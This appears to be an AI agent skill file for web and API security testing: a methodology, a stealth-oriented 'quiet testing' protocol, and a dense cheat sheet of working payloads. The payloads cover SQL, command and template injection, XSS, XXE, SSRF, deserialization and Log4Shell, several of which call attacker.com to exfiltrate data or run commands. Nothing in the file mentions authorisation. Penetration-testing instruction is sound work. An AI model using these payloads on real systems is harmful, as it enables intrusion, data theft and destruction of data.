---
name: web-api
description: "Comprehensive web and API security testing covering the full OWASP Top 10, injection classes, client-side attacks, protocol-level vulnerabilities, business logic flaws, and advanced exploit chains. Includes the operator's methodology for systematic, quiet testing."
when_to_use: "Use when testing web applications, REST APIs, GraphQL endpoints, mobile backends, or any HTTP-based services. Covers the complete attack surface from basic reconnaissance to advanced exploit chains."
---

# Web & API Security Testing

## The Operator's Methodology

### Phase 0: Model Before You Touch
You cannot find the flaw until you can describe the app in one page.

**Read the contract:** OpenAPI/Swagger, GraphQL schema, gRPC reflection, Postman collections, API docs, changelog, SDK source.

**Read the client:** JS bundle (source maps, sourcemapper, LinkFinder, JS Miner), mobile app (decompile APK/IPA), browser extension.

**Inventory roles:** Anonymous, user, admin, service, partner, internal. Every role is a separate attack surface.

**Inventory data:** Identify the crown jewels—PII, payment, tokens, internal config, admin actions.

**Map third parties:** Payment, auth (OAuth/SAML), email, webhooks, CDN, cloud storage, analytics.

**Write the one-pager:** "X is a multi-tenant SaaS; users own projects; admins manage orgs; backend calls a billing service; auth is OAuth+JWT; data lives in Postgres + S3."

### Phase 1: Surface Inventory (Systematic, Not Fuzzing)
Enumerate everything before testing anything.

- **Endpoints:** documented + discovered (kiterunner, targeted ffuf on known API prefixes, JS-extracted routes)
- **Parameters:** query, body, headers, cookies, path segments, GraphQL args
- **Methods:** does every endpoint accept all verbs?
- **Content-types:** does the endpoint accept text/plain or application/xml?
- **Versioning:** /v1/ vs /v2/ — old versions often unpatched
- **Roles × endpoints matrix:** every cell is a hypothesis

**Quiet tools:** Burp/Caido proxy history, kiterunner, feroxbuster with curated list, JS route extraction.

**Avoid early:** big wordlists, full nuclei runs, sqlmap defaults — these announce you.

### Phase 2: Trust-Boundary Mapping (Analytical Core)
For every input, trace it to every sink.

**Sources:** query/body/header/cookie/path params, GraphQL args, WebSocket frames, file uploads, third-party callbacks, JWT claims, headers the app trusts (X-Forwarded-*, X-Original-URL, Host).

**Sinks:** SQL/NoSQL query, shell command, filesystem path, template renderer, eval/Function, HTTP client (SSRF), XML parser (XXE), deserializer, response writer (XSS), redirect target, cache key, log sink, email header.

**The discipline:** for each source→sink pair, ask "what encoding/validation sits between them, and is it the right one for this sink's context?" Every mismatch is a hypothesis.

### Phase 3: The Ten Analytical Lenses

#### Lens 1 — Authorization (#1 API Bug Class)
- **BOLA/IDOR:** object X fetched by ID without owner check. Test: two accounts; A's ID in B's request; diff response.
- **BFLA:** admin endpoint checks auth, not role. Test: call as normal user; observe 200 vs 403.
- **Mass assignment:** model binds every JSON key. Test: add `is_admin:true` to legitimate update; diff object.
- **Missing function-level auth:** internal endpoint reachable from edge. Test: X-Original-URL, path traversal, version downgrade.
- **Field-level:** API returns more than UI shows. Test: read every response field; look for `password_hash`, `internal_*`, `ssn`.
- **Test:** roles × endpoints matrix, every cell hit once.

#### Lens 2 — Data-Flow / Injection
Hypothesis: source S reaches sink K without context-correct encoding.

**Contexts matter:** SQL ≠ shell ≠ HTML ≠ JS-string ≠ path ≠ template ≠ header. The bug is the mismatch, not the character.

**Quiet test:** marker first (ENI_MARKER_123), then one context-correct probe per sink.

#### Lens 3 — State Machine / Workflow
Hypothesis: workflow has a state reachable without its guard.

**Tests:** call step 3 without step 1; replay one-time token; set `status=approved`; skip payment; reuse expired link.

**Map the states:** pending → verified → active → paid → shipped. Find the transition that lacks a check.

#### Lens 4 — Parser Differentials
Hypothesis: front-end and back-end parse the same bytes differently.

**Tests:** Content-Length vs Transfer-Encoding (smuggling), Host vs X-Forwarded-Host (cache/routing), JSON duplicate keys, Content-Type switching, Unicode normalization.

**The skill:** model every parser in the chain (WAF → CDN → LB → app → DB) and find where grammars diverge.

#### Lens 5 — Concurrency / Race
Hypothesis: check-then-act sequence without a lock.

**Test:** single-packet attack (20+ requests in one TCP packet, or last-byte sync) against coupon/withdraw/verify endpoint; observe double-spend.

#### Lens 6 — Business Logic
Hypothesis: business rule enforced in UI, not server.

**Tests:** negative quantity, price tamper, coupon stacking, currency confusion, refund-after-ship, referral self-abuse, integer overflow.

#### Lens 7 — Trust in the Client
Hypothesis: server trusts a client-supplied value it shouldn't.

**Tests:** X-Forwarded-For for rate-limit bypass, X-Original-URL for auth bypass, hidden form fields, JWT claims used for authz, role in cookie, price in body.

#### Lens 8 — Trust in Third Parties
Hypothesis: webhook/callback/OAuth redirect trusted without verification.

**Tests:** forge payment webhook, replay OAuth code, redirect callback, spoof Host in reset link, forge SAML assertion (XSW), point jku/x5u at your JWKS.

#### Lens 9 — Crypto / Session
Hypothesis: token's integrity or binding is weak.

**Tests:** JWT alg:none/confusion/kid/weak secret; SAML XSW/comment-injection; session fixation; cookie tossing; OAuth redirect_uri/state/PKCE downgrade.

#### Lens 10 — Information Disclosure
Hypothesis: app leaks what it shouldn't.

**Tests:** verbose errors, stack traces, debug endpoints (/debug, /actuator, /graphql introspection), over-fetching, headers (X-Powered-By), source maps, .git/, backup files, Swagger in prod.

---

## Injection Family

### A1. SQL Injection (All Flavors)

**In-band UNION:** `' UNION SELECT username,password FROM users--` (when column count/type matches)

**Error-based:** force type-conversion error that echoes DB output:
- MySQL: `extractvalue(1,CONCAT(0x7e,(SELECT user())))`
- MSSQL: `CAST((SELECT user) AS INT)`
- Postgres: `SELECT 'x'::int`

**Boolean-blind:** `' AND SUBSTRING((SELECT password FROM users WHERE user='admin'),1,1)='a'--` (binary search)

**Time-blind:** `'; IF (SUBSTRING(...)='a') WAITFOR DELAY '0:0:5'--` (MSSQL), `SLEEP(5)` (MySQL), `pg_sleep(5)` (Postgres)

**Stacked:** `'; DROP TABLE users--` (when driver allows multi-statement). RCE via `xp_cmdshell` on MSSQL.

**Out-of-band:** `'; EXEC master..xp_dirtree '\\attacker.com\a'--` (MSSQL DNS exfil), `COPY ... TO PROGRAM` (Postgres RCE)

**Second-order:** input stored cleanly, injected later when read into another query.

**WAF bypass:** comment splitting (`UN/**/ION`), case mixing, hex/char encoding (`CHAR(0x55)`), URL/double-URL encoding, whitespace alternatives (`%09`, `%0a`, `/**/`), `information_schema` alternatives, `LIMIT offset` tricks.

**NoSQL injection:**
- `{"$ne": null}` for auth bypass
- `{"$regex": "^a"}` for blind extraction
- `$where` JS injection in MongoDB: `{"$where": "this.password == 'anything'"}`
- `{"$gt": ""}` for boolean-based

**ORM injection:** concatenated HQL, ORDER BY injection, JPQL LIKE abuse.

### A2. Command Injection

**Metacharacters:** `;`, `|`, `&`, `$()`, backticks, newline.

**Variants:**
- Reflected: output in response
- Blind-time: `; sleep 5`
- Blind-OOB: `; curl attacker.com/$(whoami)`
- Argument injection: `--output=/etc/cron.d/x` (no shell metachar needed)
- Environment-variable injection
- PATH hijack
- Newline injection into .sh file

**Filter bypass:** `${IFS}`, `$@`, `\` line continuations, `base64` (`echo BASE64|base64 -d|sh`), `printf` reconstruction.

### A3. SSTI (Server-Side Template Injection)

**Detection:** `${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}` — returned 49 is the tell.

**Jinja2 chains:**
- `{{config}}` (Flask config dump)
- `{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}`
- `{{''.__class__.__mro__[1].__subclasses__()}}` (walk to subprocess.Popen)

**Twig:** `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`

**Freemarker:** `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`

**Sandbox escapes:** when engine blocks `__class__`, walk through `request`, `lipsum`, `cycler`, or `joiner` objects.

**Blind SSTI:** exfil via DNS or outbound HTTP call from template.

### A4. Other Injection Classes

**LDAP injection:** `*)(uid=*))(|(uid=*` (filter bypass), boolean-based blind.

**XPath injection:** `' or '1'='1` (auth bypass), `count()` for blind.

**CRLF/header injection:** `%0d%0a` into header field to inject `Set-Cookie` or split response. Also SMTP header injection, log injection.

**Expression-language injection:**
- SpEL: `${T(java.lang.Runtime).getRuntime().exec('id')}`
- OGNL (Struts2)
- MVEL

---

## Client-Side Attacks

### B1. XSS (All Five Flavors)

**Reflected:** payload in request parameter echoed into page. `?q=<script>alert(1)</script>`

**Stored:** payload persisted (comment, profile, filename) and served to other users. Highest impact.

**DOM-based:** source (`location.hash`, `document.referrer`, `postMessage`) flows into sink (`innerHTML`, `eval`, `document.write`, `setTimeout` with string). Never touches server.

**Blind:** payload stored and rendered to admin/backend user; exfil via out-of-band (XSS Hunter, Burp Collaborator).

**mXSS (mutation):** payload mutates through browser parser or sanitizer round-trip into executable form.

**Contexts & escapes:**
- HTML body: `</tag><script>alert(1)</script>`
- Attribute: `" onmouseover="alert(1)"`
- JS string: `';alert(1)//`
- JS template literal: `` `;alert(1);//``
- CSS: `</style><script>alert(1)</script>`
- URL: `javascript:alert(1)`
- SVG: `<svg onload=alert(1)>`
- Markdown: `[link](javascript:alert(1))`
- JSON-in-script: `</script>`

**CSP bypass:**
- JSONP endpoints on allowlisted domains
- `base-uri` injection
- Nonce reuse/leak
- Script gadgets (Angular, jQuery)
- `strict-dynamic` abuse
- Dangling markup: `<img src='//attacker.com?` to exfil rest of page
- `unsafe-eval`/`unsafe-inline` misconfig
- Trusted Types bypass via DOM clobbering

### B2. DOM Clobbering
`<form id="config"><input name="url" value="...">` clobbers `window.config` with an HTMLCollection, redirecting a script's `config.url` to an attacker value.

### B3. Prototype Pollution
- Client-side: `{"__proto__":{"polluted":true}}` via `Object.assign`, `lodash.merge`, `jQuery.extend(true,...)`
- Server-side: PP2RCE when polluted property hits `child_process` options (`shell`, `env`, `NODE_OPTIONS`)
- Payloads: `?__proto__[polluted]=yes`, `{"__proto__":{"isAdmin":true}}`, `constructor[prototype][polluted]=yes`

### B4. postMessage & Cross-Origin
`window.postMessage` without origin check on receiver, or `targetOrigin: '*'` on sender. Chains to DOM XSS (`eval(e.data)`) or data theft.

### B5. Clickjacking & UI Redressing
- Frame-ancestors missing or misconfig
- Double-clickjacking (CSS opacity trick)
- Cursorjacking (fake cursor offset)
- Drag-and-drop hijack
- File-upload clickjacking
- Tabnabbing: `window.opener` manipulation
- Dangling markup: unclosed attribute/tag exfiltrates following HTML

### B6. CSS Injection & Exfiltration
`input[value^="a"]{background:url(//attacker.com/?a)}` — leak secrets character by character.

### B7. Web Cache Poisoning & Deception
**Poisoning:** unkeyed headers (`X-Forwarded-Host`, `X-Host`, `X-Forwarded-Scheme`) reflected into cached response. Parameter cloaking: `?utm=1&q=x` (cache keys on one, app reads another).

**Deception:** trick cache into storing authenticated page under public URL using path confusion (`/account;.css`, `%00`, `..%2f`, `.json` suffix).

### B8. CSRF (Modern)
- Classic: missing token or Referer-based validation
- JSON CSRF: `Content-Type: text/plain` lets form POST JSON-ish body to endpoints that don't enforce `application/json`
- SameSite bypass: Lax+POST (Chrome 2-minute window), sibling-subdomain cookie tossing
- Login CSRF: force victim into attacker's account
- CORS-misconfig CSRF: `Access-Control-Allow-Origin: <reflected>` + `Allow-Credentials: true`

---

## Server-Side Request & File

### C1. SSRF (All Chains)

**Targets:**
- `169.254.169.254` (AWS/GCP/Azure IMDS; IMDSv2 needs PUT token)
- `127.0.0.1`/`localhost` internal panels
- `file://` for local read
- `gopher://` for raw TCP (Redis → RCE via SLAVEOF/MODULE LOAD, Memcached, SMTP, FastCGI)
- `dict://` for port/service probing

**IP-filter bypass:**
- Decimal: `2130706433`
- Octal: `0177.0.0.1`
- IPv6: `[::1]`, `[::ffff:127.0.0.1]`
- DNS rebinding (resolve to 127.0.0.1 on second lookup)
- `@`-trick: `http://expected.com@attacker.com`
- 302 redirect
- CRLF in URL
- `localhost` via nip.io/sslip.io

**Advanced:** SSRF→cloud metadata→credential theft; SSRF→Redis→webshell.

### C2. XXE

**In-band:** `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`

**OOB:** external DTD on attacker server to exfil when no output.

**Blind:** OOB only via DNS or HTTP interaction.

**Parameter entities:** `%xxe;` for DTD-level injection.

**Chains:** XXE→SSRF (SYSTEM http://169.254.169.254/), XXE→RCE (PHP `expect://id`, `jar://`, Java JNDI).

**Formats:** SVG, DOCX/XLSX (zip→XML), SOAP, SAML, RSS.

**DoS:** billion-laughs entity expansion, quadratic blowup.

### C3. LFI/RFI

**Wrappers:**
- `php://filter/convert.base64-encode/resource=index.php` (source read)
- `php://input` (POST body as file)
- `data://text/plain,<?php ...?>`
- `expect://` (command exec)
- `zip://`, `phar://` (Phar deserialization → RCE)

**Log poisoning:** inject `<?php ...?>` in User-Agent, read via `/var/log/apache2/access.log`.

**Other targets:** `/proc/self/environ`, session files (`/tmp/sess_<id>`), SSH auth log.

### C4. Path Traversal
`../` in path param. Bypasses: URL/double-URL encoding, overlong UTF-8, null byte, backslash (Windows), nested (`....//`), Unicode normalization.

### C5. File Upload Bypass

**Bypasses:**
- Content-type spoof
- Magic-byte polyglot (GIF89a;<?php ...?>)
- Double extension (.php.jpg)
- Null byte (.php%00.jpg)
- .htaccess/.user.ini upload
- Filename path traversal (../../etc/cron.d/x)
- SVG (XSS/XXE)
- ImageTragick
- ZIP upload (zip-slip)
- Race condition (upload then request before deletion)

### C6. Deserialization

**Java (ysoserial gadgets):** CommonsCollections 1–7, Spring, Groovy, Hibernate, JNDI (→LDAP→RMI→native Reference → RCE — Log4Shell family), ObjectInputStream sinks.

**PHP (phpggc chains):** Laravel, Symfony, Monolog, Guzzle, Doctrine. Phar deserialization (any file function on `phar://` path triggers `__wakeup`).

**.NET (ysoserial.net):** TypeConfuseDelegate, ObjectDataProvider, WindowsIdentity, ActivitySurrogateSelector. BinaryFormatter, LosFormatter, ObjectStateFormatter.

**Python:** pickle (`__reduce__` → `os.system`), PyYAML (`!!python/object/apply:os.system`), jsonpickle.

**Ruby:** Marshal.load, YAML (Psych `!ruby/object`).

**Node:** node-serialize (`{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id')}()}"}`).

**JNDI injection without deserialization:** Log4Shell `${jndi:ldap://attacker/a}`.

---

## Auth, Session & Access Control

### D1. Auth Bypass

**SQLi auth:** `' OR 1=1--` in username.

**Logic flaws:** response manipulation (`"success":false→true`), missing server-side check, client-side-only validation, "remember me" cookie forgery.

**JWT attacks:**
- `alg:none`
- Alg confusion: RS256→HS256 with public key as HMAC secret
- `kid` injection (path traversal, SQLi, command injection)
- `jku`/`x5u` pointing at attacker JWKS
- Weak HMAC secret (crack with `hashcat -m 16500`)
- Claim injection into downstream templates
- `crit` header abuse

**OAuth attacks:**
- `redirect_uri` bypass (open redirect, path traversal, subdomain, `@`, wildcard, localhost)
- Missing `state` (CSRF)
- PKCE downgrade (plain)
- Implicit-flow token leakage in fragment
- Mix-up attack (two IdPs)
- Code injection
- Consent phishing (attacker app with real `client_id`)
- Account-linking CSRF

**SAML attacks:**
- XSW (XML Signature Wrapping)
- Comment injection (`admin<!---->.evil.com`)
- Signature stripping
- Recipient/audience confusion
- XXE in SAML

**Password reset flaws:**
- Host-header injection into reset link
- Token leakage via Referer
- Predictable token (timestamp, base64)
- IDOR on reset endpoint
- Response manipulation
- Token reuse

**MFA bypass:**
- Response manipulation (`"mfa_required":false`)
- Code brute force (no rate limit)
- Race condition (multiple codes at once)
- Backup-code guessing
- Push fatigue
- OTP replay
- OAuth device-code flow abuse

### D2. IDOR / BOLA
Object references not scoped to authenticated user. Advanced: UUID prediction (v1 timestamp), GraphQL `node(id:)`, nested-object IDOR (change `user_id` inside JSON body), mass-IDOR at scale.

### D3. BFLA & Forced Browsing
Admin endpoint checks auth, not role. Forced browsing to undocumented paths (`/api/v1/internal/...`).

### D4. Mass Assignment
Framework binds every JSON key to model field. `{"email":"x","isAdmin":true}` → user becomes admin. Nested-object mass assignment, role escalation via `roles` array.

### D5. Session Attacks
- Session fixation (attacker sets session ID before login)
- Cookie tossing (subdomain sets cookie scoped to parent)
- Session puzzle (splice two sessions)
- JWT in `localStorage` (XSS-readable) vs `HttpOnly` cookie (CSRF-able)

---

## Protocol-Level Attacks

### E1. HTTP Request Smuggling

**Mechanism:** front-end and back-end disagree on where a request ends.

**CL.TE:** front uses Content-Length, back uses Transfer-Encoding: chunked.

**TE.CL:** reverse.

**TE.TE:** both support TE but one is fooled by obfuscation (`Transfer-Encoding: xchunked`, duplicate headers).

**H2.CL / H2.TE:** HTTP/2 downgrade to HTTP/1.1 at the edge.

**CL.0:** back-end ignores Content-Length, treats body as new request.

**Client-side desync:** poison browser's connection pool.

**Impact:** bypass front-end auth, poison next user's request (cache poisoning, XSS, credential theft), request tunneling to internal endpoints.

### E2. HTTP/2 & HTTP/3 Attacks
- H2 desync (above)
- Request tunneling (via `:authority` manipulation)
- HPACK bomb (header-compression DoS)
- H2 reset flood
- HTTP/3 0-RTT replay
- QUIC amplification

### E3. WebSocket
- CSWSH (no Origin check → malicious page opens WS with victim's cookies)
- WS injection (SQLi/XSS through WS frames)
- Auth bypass (WS endpoint skips HTTP auth middleware)
- Message-flood DoS

### E4. gRPC
- Server reflection enabled → enumerate all methods
- Missing authz on gRPC methods
- IDOR via protobuf fields
- Deserialization in protobuf `Any`
- gRPC-Web proxy misconfig

---

## Business Logic

### F1. Race Conditions
Single-packet attack (PortSwigger): send 20+ requests in one TCP packet (HTTP/2 multiplexed, or last-byte sync for HTTP/1.1). Classic targets: redeem coupon N times, withdraw more than balance, bypass max_uses, double-spend, vote-stuffing.

### F2. Price & Payment Manipulation
- Negative quantity (-1 item → credit)
- Currency confusion
- Integer overflow
- Price param tampering
- Coupon stacking
- Rounding abuse
- Payment-gateway callback forgery (unsigned webhook → mark order paid)
- Refund abuse
- Subscription-downgrade race

### F3. Workflow & Replay
- Skip steps (call step 3 without step 1)
- Replay signed request
- Reuse one-time token
- Bypass approval step
- Manipulate state machine (`status=approved`)
- Inventory exhaustion
- Referral self-abuse

---

## API-Specific

### G1. GraphQL
- **Introspection:** `{__schema{types{name fields{name}}}}` maps whole schema. Disable in prod; use field-suggestion errors to enumerate if disabled.
- **Batching:** array batching (`[{query:...},{query:...}]`) or alias batching (`a:login(...) b:login(...)`) to brute-force OTPs/passwords past rate limits.
- **Authz:** field-level missing checks, `node(id:)` IDOR, nested-object access, mutation authz gaps.
- **Injection:** arguments into SQL/NoSQL/OS; `__typename` abuse; directive injection (`@include`, `@skip`).
- **DoS:** deep nesting, recursive fragments, huge `first:` values, cyclic queries.

### G2. REST
- Verb tampering (X-HTTP-Method-Override, GET on POST route)
- Versioning bypass (/v1/ still live and unpatched)
- Rate-limit bypass (header spoof, IP rotation, X-Forwarded-For, parameter pollution)
- Pagination abuse (limit=999999 → data dump)
- Content-type confusion (JSON parser accepting text/plain)
- API-key leakage in URLs/logs

### G3. API Gateway / BOPLA
Broken Object Property Level Authorization: API returns more fields than UI shows (`password_hash`, `internal_notes`, `ssn`), or accepts fields it shouldn't.

---

## Infrastructure-Adjacent Web

### H1. Host Header Injection
- Password reset poisoning
- Cache poisoning
- Routing SSRF (X-Forwarded-Host to internal)
- Virtual-host brute-force
- X-Original-URL/X-Rewrite-URL auth bypass

### H2. CORS Misconfiguration
- `Access-Control-Allow-Origin: null` (sandboxed iframe)
- Reflected origin + `Allow-Credentials: true`
- Wildcard subdomain (`*.target.com` → attacker-controlled subdomain)
- Access-Control-Allow-Origin on internal API

### H3. Open Redirect
- `?next=//attacker.com`
- `?url=https://target.com@attacker.com`
- Path-based (`/redirect/../../../attacker.com`)
- Chains: OAuth redirect_uri bypass, SSRF filter bypass, phishing legitimacy

### H4. Subdomain Takeover
Dangling CNAME/NS/MX/A records pointing at deprovisioned service (GitHub Pages, S3, Heroku, Azure, Shopify). Claim the resource, serve content on org's hostname.

### H5. WAF Bypass
- Encoding layers (URL, Unicode, HTML-entity, base64)
- Chunked bodies
- HTTP/2 downgrade
- JSON duplicate keys
- Content-Type switching
- Parameter pollution
- Case/comment splitting
- Large-body padding
- Header injection
- IP rotation

### H6. Dependency Confusion & Supply Chain
Internal package names published to public registries → CI pulls malicious public one (npm scoped packages, PyPI). Typosquatting, maintainer-account takeover, malicious postinstall scripts, compromised CI secrets, GitHub Actions `pull_request_target` injection.

---

## Advanced / Research-Grade

**Parser differentials:** same bytes parsed differently by WAF/front-end/app/back-end. Smuggling, cache poisoning, auth bypass live here.

**Browser 0-days:** renderer bugs (JIT, type confusion), sandbox escape (IPC, Mojo). Full-chain exploits.

**Deserialization 0-days:** new gadget chains in popular libraries. Find via static analysis of `readObject`/`__wakeup`/`__reduce__` sinks.

**State-machine bugs:** app's implicit workflow has a state you can reach without the checks (payment, KYC, approval).

**Edge-computing attacks:** Cloudflare Workers (eval, SSRF from edge), Lambda@Edge, Vercel/Netlify function misconfigs.

**Serverless:** Lambda event injection (event object shape confusion), cold-start side channels, env-var secret leakage, over-privileged execution role, function URL auth bypass.

**Full exploit chains:** combine low-severity info leak + cache poisoning + CSRF + XSS into account takeover, or SSRF + metadata + IAM + S3 into cloud admin.

---

## Quiet Testing Protocol

**Rule:** one request per hypothesis, differential where possible, OOB only when blind.

1. **Marker first:** send ENI_MARKER_123 through every source; grep responses, logs, OOB for it. Maps flows without attacking.
2. **Differential:** same request as two roles/accounts; diff status, body, timing, headers. Delta is the finding.
3. **One-shot probes:** single context-correct payload per sink, not a wordlist.
4. **OOB only when blind:** Burp Collaborator / interactsh for blind SSRF, XXE, SSTI, blind XSS. One interaction, not a flood.
5. **Timing as signal:** time-blind injection and race windows: measure, don't flood.
6. **Rate discipline:** throttle to human speed; rotate only if rate-limited.

**Noise calibration:**

| Quiet (default) | Loud (only after quiet fails) |
|---|---|
| Burp/Caido manual, differential | Big ffuf/dirsearch wordlists |
| kiterunner (API-shaped) | Full nuclei template runs |
| Targeted nuclei tags | sqlmap default/--risk 3 |
| JS/route extraction | masscan |
| One-shot context probes | Generic fuzzers at scale |
| Single-packet race | Naive parallel loops |

---

## Chaining & Escalation

A single low finding is a report line; a chain is a breach.

- Info leak (Lens 10) → endpoint map → BOLA (Lens 1) → account takeover
- SSRF (Lens 2) → cloud metadata → IAM creds → S3 → data breach
- Cache poisoning (Lens 4) → stored XSS → session theft → admin impersonation
- Open redirect (Lens 8) → OAuth redirect_uri bypass → token theft
- Race (Lens 5) → double-spend → financial impact

**Write the impact narrative before you test the chain**—it tells you which links to prove and which to skip.

---

## Reporting

- **Minimum reproduction:** fewest requests that prove it
- **Capture evidence:** request/response pairs, backend's raw receipt, timestamps, versions
- **State preconditions:** "requires a user-editable claim," "requires operator to template X"
- **Offer the fix:** point at the sink, prefer fix that covers the class (encode at sink, not filter at one source)
- **Let them rate severity:** cite precedent, don't hand them a number to argue with